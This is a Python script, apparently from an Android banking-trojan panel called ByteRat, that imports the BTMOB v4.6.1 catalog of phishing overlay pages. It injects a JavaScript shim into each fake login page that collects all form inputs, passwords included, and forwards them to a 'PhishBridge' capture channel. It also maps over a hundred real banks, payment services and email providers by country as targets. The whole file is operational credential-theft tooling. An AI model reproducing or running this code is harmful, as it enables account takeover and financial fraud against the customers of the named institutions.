#!/usr/bin/env python3
"""Import the BTMOB v4.6.1 phishing page catalog into the panel.

Source: ``BTMOB_v4.6.1/Resources/injections/*.zip`` (one HTML per zip, all
calling ``Android.returnResult(json)``). Every page gets a shim that forwards
the JSON to our ``PhishBridge`` (or to the panel preview via postMessage), and
is saved under ``server/panel/injections/<package>.html`` with a metadata
manifest next to it.

Usage:
    scripts/import-injections.py "/path/to/Btmob 4.6.1/BTMOB_v4.6.1/Resources/injections"
"""
import json
import re
import shutil
import sys
import tempfile
import zipfile
from pathlib import Path

ROOT = Path(__file__).resolve().parent.parent
OUT = ROOT / "server" / "panel" / "injections"

# Same limits as the browser importer (docs/operations/injecao.md).
MAX_PAGE_BYTES = 12 * 1024 * 1024
MAX_ZIP_FILES = 400

SHIM = r"""
<script>
/* ByteRat preview/capture shim: BTMOB pages call Android.returnResult(json). */
(function(){
  function collect(){
    var o = {};
    var els = document.querySelectorAll('input,select,textarea');
    for (var i = 0; i < els.length; i++) {
      var el = els[i], k = el.name || el.id;
      if (!k || k === 'sumbit') continue;
      if (el.type === 'checkbox' || el.type === 'radio') { if (el.checked) o[k] = el.value || 'on'; continue; }
      if (el.type === 'hidden' && !el.value) continue;
      o[k] = el.value;
    }
    return o;
  }
  function deliver(raw){
    var data;
    try { data = JSON.parse(raw); } catch (e) { data = { raw: String(raw) }; }
    data.__page = document.title || '';
    try {
      if (window.PhishBridge && window.PhishBridge.submit) {
        window.PhishBridge.submit(JSON.stringify(data));
        setTimeout(function(){ try { window.PhishBridge.done(); } catch (e) {} }, 350);
        return;
      }
    } catch (e) {}
    try { if (window.parent && window.parent !== window) parent.postMessage({ type: 'phish_preview_submit', data: data }, '*'); } catch (e) {}
  }
  window.Android = window.Android || {};
  window.Android.returnResult = function(raw){ deliver(raw); };
  // Pages whose button does not call Android still deliver on submit.
  document.addEventListener('submit', function(){ setTimeout(function(){ deliver(JSON.stringify(collect())); }, 60); }, true);
  document.addEventListener('click', function(ev){
    var t = ev.target;
    if (!t || !t.closest) return;
    var btn = t.closest('input[type=button],input[type=submit],button');
    if (!btn) return;
    var code = btn.getAttribute('onclick') || '';
    if (code.indexOf('Android') !== -1 || !document.querySelector('input[type=password]')) return;
    setTimeout(function(){ deliver(JSON.stringify(collect())); }, 120);
  }, true);
})();
</script>
"""

# Brand -> (label, group). Brazilian brands first; package can be `com.itau.*`.
BRANDS = {
    "itau": ("Itaú", "Brasil"),
    "nubank": ("Nubank", "Brasil"),
    "bradesco": ("Bradesco", "Brasil"),
    "caixa": ("Caixa", "Brasil"),
    "santander": ("Santander", "Brasil"),
    "bancoob": ("Bancoob", "Brasil"),
    "sicoob": ("Sicoob", "Brasil"),
    "sicredi": ("Sicredi", "Brasil"),
    "picpay": ("PicPay", "Brasil"),
    "mercadopago": ("Mercado Pago", "Brasil"),
    "pagseguro": ("PagSeguro", "Brasil"),
    "infinitepay": ("InfinitePay", "Brasil"),
    "banrisul": ("Banrisul", "Brasil"),
    "banestes": ("Banestes", "Brasil"),
    "bancodobrasil": ("Banco do Brasil", "Brasil"),
    "bb": ("Banco do Brasil", "Brasil"),
    "bmg": ("BMG", "Brasil"),
    "btg": ("BTG Pactual", "Brasil"),
    "original": ("Banco Original", "Brasil"),
    "neon": ("Neon", "Brasil"),
    "next": ("Next", "Brasil"),
    "inter": ("Inter", "Brasil"),
    "c6": ("C6 Bank", "Brasil"),
    "stone": ("Stone", "Brasil"),
    "safra": ("Safra", "Brasil"),
    "votorantim": ("Votorantim", "Brasil"),
    "will": ("Will Bank", "Brasil"),
    "creditas": ("Creditas", "Brasil"),
    "agibank": ("Agibank", "Brasil"),
    "daycoval": ("Daycoval", "Brasil"),
    "sofisa": ("Sofisa", "Brasil"),
    "abcbrasil": ("ABC Brasil", "Brasil"),
    "alfa": ("Alfa", "Brasil"),
    "arbi": ("Arbi", "Brasil"),
    "mercantil": ("Mercantil", "Brasil"),
    "parana": ("Paraná", "Brasil"),
    "bnb": ("Banco do Nordeste", "Brasil"),
    "brb": ("BRB", "Brasil"),
    "bv": ("BV", "Brasil"),
    "xp": ("XP", "Brasil"),
    "rico": ("Rico", "Brasil"),
    "modal": ("Modal", "Brasil"),
    "pan": ("Banco Pan", "Brasil"),
    "porto": ("Porto", "Brasil"),
    "caixadirecta": ("Caixa Direta", "Portugal"),
    "cgd": ("Caixa Geral de Depósitos", "Portugal"),
    "millennium": ("Millennium", "Portugal"),
    "bcp": ("BCP", "Portugal"),
    "bpi": ("BPI", "Portugal"),
    "novobanco": ("Novo Banco", "Portugal"),
    "montepio": ("Montepio", "Portugal"),
    "activobank": ("ActivoBank", "Portugal"),
    "bbva": ("BBVA", "Espanha"),
    "caixabank": ("CaixaBank", "Espanha"),
    "lacaixa": ("La Caixa", "Espanha"),
    "sabadell": ("Sabadell", "Espanha"),
    "bankia": ("Bankia", "Espanha"),
    "unicaja": ("Unicaja", "Espanha"),
    "ibercaja": ("Ibercaja", "Espanha"),
    "kutxabank": ("Kutxabank", "Espanha"),
    "imagin": ("ImaginBank", "Espanha"),
    "cajamar": ("Cajamar", "Espanha"),
    "cajasur": ("Cajasur", "Espanha"),
    "cajasiete": ("Cajasiete", "Espanha"),
    "evobanco": ("EVO Banco", "Espanha"),
    "abanca": ("Abanca", "Espanha"),
    "bankinter": ("Bankinter", "Espanha"),
    "triodos": ("Triodos", "Espanha"),
    "openbank": ("Openbank", "Espanha"),
    "popular": ("Banco Popular", "Rep. Dominicana"),
    "mibanco": ("MiBanco", "Peru"),
    "bienlinea": ("Bienlinea", "Guatemala"),
    "barclays": ("Barclays", "Reino Unido"),
    "hsbc": ("HSBC", "Reino Unido"),
    "lloyds": ("Lloyds", "Reino Unido"),
    "halifax": ("Halifax", "Reino Unido"),
    "natwest": ("NatWest", "Reino Unido"),
    "monzo": ("Monzo", "Reino Unido"),
    "revolut": ("Revolut", "Reino Unido"),
    "chase": ("Chase", "EUA"),
    "bofa": ("Bank of America", "EUA"),
    "capitalone": ("Capital One", "EUA"),
    "discover": ("Discover", "EUA"),
    "att": ("AT&T", "EUA"),
    "cibc": ("CIBC", "Canadá"),
    "bmo": ("BMO", "Canadá"),
    "scotiabank": ("Scotiabank", "Canadá"),
    "td": ("TD Bank", "Canadá"),
    "nab": ("NAB", "Austrália"),
    "commbank": ("CommBank", "Austrália"),
    "westpac": ("Westpac", "Austrália"),
    "anz": ("ANZ", "Austrália"),
    "boq": ("BOQ", "Austrália"),
    "bendigo": ("Bendigo", "Austrália"),
    "suncorp": ("Suncorp", "Austrália"),
    "cua": ("CUA", "Austrália"),
    "raiffeisen": ("Raiffeisen", "Europa"),
    "akbank": ("Akbank", "Turquia"),
    "garanti": ("Garanti", "Turquia"),
    "finansbank": ("Finansbank", "Turquia"),
    "kuveytturk": ("Kuveyt Türk", "Turquia"),
    "papara": ("Papara", "Turquia"),
    "isbank": ("İş Bankası", "Turquia"),
    "ziraat": ("Ziraat", "Turquia"),
    "leumi": ("Leumi", "Israel"),
    "hapoalim": ("Hapoalim", "Israel"),
    "mizrahi": ("Mizrahi", "Israel"),
    "discount": ("Discount", "Israel"),
    "paypal": ("PayPal", "Global"),
    "skrill": ("Skrill", "Global"),
    "neteller": ("Neteller", "Global"),
    "kraken": ("Kraken", "Global"),
    "amazon": ("Amazon", "Global"),
    "instagram": ("Instagram", "Global"),
    "outlook": ("Outlook", "Global"),
    "hotmail": ("Hotmail", "Global"),
    "gmail": ("Gmail", "Global"),
    "imo": ("imo", "Global"),
    "telegram": ("Telegram", "Global"),
}

TLD_GROUP = {
    "pt": "Portugal", "es": "Espanha", "at": "Áustria", "be": "Bélgica",
    "au": "Austrália", "cc": "Global", "de": "Alemanha", "nl": "Holanda",
    "fr": "França", "it": "Itália", "in": "Índia", "ru": "Rússia",
    "tr": "Turquia", "gr": "Grécia", "pl": "Polônia", "ro": "Romênia",
    "hu": "Hungria", "cz": "Chéquia", "sk": "Eslováquia", "hr": "Croácia",
    "rs": "Sérvia", "bg": "Bulgária", "ua": "Ucrânia", "lt": "Lituânia",
    "lv": "Letônia", "ee": "Estônia", "fi": "Finlândia", "se": "Suécia",
    "no": "Noruega", "dk": "Dinamarca", "ch": "Suíça", "ie": "Irlanda",
    "gb": "Reino Unido", "uk": "Reino Unido", "ca": "Canadá", "us": "EUA",
    "mx": "México", "ar": "Argentina", "cl": "Chile", "co": "Colômbia",
    "pe": "Peru", "gt": "Guatemala", "cr": "Costa Rica", "do": "Rep. Dominicana",
}

GENERIC_TITLE = {"", "-", "login", "log in", "sign in", "signin", "home",
                 "app", "btrl", "bank", "banking", "online banking"}

GROUP_ORDER = ["Brasil", "Portugal", "Espanha"]
NAME_RE = re.compile(r"^[A-Za-z0-9._-]+$")


def group_for(stem: str, brand_group: str) -> str:
    """A real country prefix (de., pl., pt.) wins over the brand's home."""
    tld = stem.lower().split(".")[0]
    if tld in TLD_GROUP and tld not in ("cc", "us", "gb", "uk"):
        return TLD_GROUP[tld]
    return brand_group


def label_for(stem: str, title: str) -> tuple[str, str]:
    low = stem.lower()
    for brand, pair in BRANDS.items():
        if re.search(r"(^|[._-])" + re.escape(brand) + r"([._-]|$)", low):
            return pair[0], group_for(stem, pair[1])
    clean = re.sub(r"\s+", " ", title).strip()
    if clean.lower() not in GENERIC_TITLE and 2 < len(clean) <= 48:
        return clean, TLD_GROUP.get(low.split(".")[0], "Outros")
    parts = [p for p in re.split(r"[._-]", stem) if p and p not in ("com", "net", "org", "android", "mobile", "app", "launcher")]
    label = parts[-1].replace("-", " ").title() if parts else stem
    return label, TLD_GROUP.get(low.split(".")[0], "Outros")


def import_into(src: Path, out: Path) -> int:
    """Build a complete catalog in a temp dir, then swap it in."""
    zips = sorted(src.glob("*.zip"))
    if not zips:
        raise RuntimeError(f"nenhum .zip em {src}")

    parent = out.parent
    parent.mkdir(parents=True, exist_ok=True)
    staging = Path(tempfile.mkdtemp(dir=parent, prefix=".inj-import-"))
    backup = parent / f".inj-backup-{staging.name}"
    try:
        items = []
        for zip_path in zips:
            stem = zip_path.stem
            if not NAME_RE.match(stem):
                print(f"skip unsafe name: {stem}", file=sys.stderr)
                continue
            with zipfile.ZipFile(zip_path) as zf:
                infos = zf.infolist()
                if len(infos) > MAX_ZIP_FILES:
                    print(f"skip {stem}: {len(infos)} arquivos (limite {MAX_ZIP_FILES})", file=sys.stderr)
                    continue
                pages = [i for i in infos if i.filename.lower().endswith((".html", ".htm"))]
                if len(pages) != 1:
                    print(f"skip {stem}: {len(pages)} html files", file=sys.stderr)
                    continue
                page = pages[0]
                if page.file_size > MAX_PAGE_BYTES or page.compress_size > MAX_PAGE_BYTES:
                    print(f"skip {stem}: página grande demais ({page.file_size} bytes)", file=sys.stderr)
                    continue
                html = zf.read(page).decode("utf-8", "replace")
            if len(html.encode("utf-8")) > MAX_PAGE_BYTES:
                print(f"skip {stem}: página grande demais após decodificar", file=sys.stderr)
                continue
            m = re.search(r"<title[^>]*>(.*?)</title>", html, re.I | re.S)
            title = re.sub(r"\s+", " ", m.group(1)).strip() if m else ""
            label, group = label_for(stem, title)
            if re.search(r"</body\s*>", html, re.I):
                html = re.sub(r"(</body\s*>)", lambda mm: SHIM + mm.group(1), html, flags=re.I)
            else:
                html += SHIM
            (staging / (stem + ".html")).write_text(html, encoding="utf-8")
            items.append({"id": stem, "label": label, "pkg": stem, "group": group,
                          "file": stem + ".html"})

        if not items:
            raise RuntimeError("nenhuma página válida encontrada; catálogo anterior mantido")

        def key(it):
            g = it["group"]
            rank = GROUP_ORDER.index(g) if g in GROUP_ORDER else (999 if g == "Outros" else 100)
            return (rank, g, it["label"].lower())

        items.sort(key=key)
        (staging / "catalog.json").write_text(
            json.dumps(items, ensure_ascii=False, indent=1), encoding="utf-8")

        if out.exists():
            out.rename(backup)
        try:
            staging.rename(out)
        except Exception:
            if backup.exists() and not out.exists():
                backup.rename(out)
            raise
        shutil.rmtree(backup, ignore_errors=True)
        print(f"imported {len(items)} pages into {out}")
        return len(items)
    finally:
        shutil.rmtree(staging, ignore_errors=True)


def main() -> int:
    src = Path(sys.argv[1] if len(sys.argv) > 1 else "").expanduser()
    if not src.is_dir():
        print(f"source dir not found: {src}", file=sys.stderr)
        return 1
    try:
        import_into(src, OUT)
    except Exception as exc:
        print(f"import falhou: {exc}", file=sys.stderr)
        return 1
    return 0


if __name__ == "__main__":
    raise SystemExit(main())
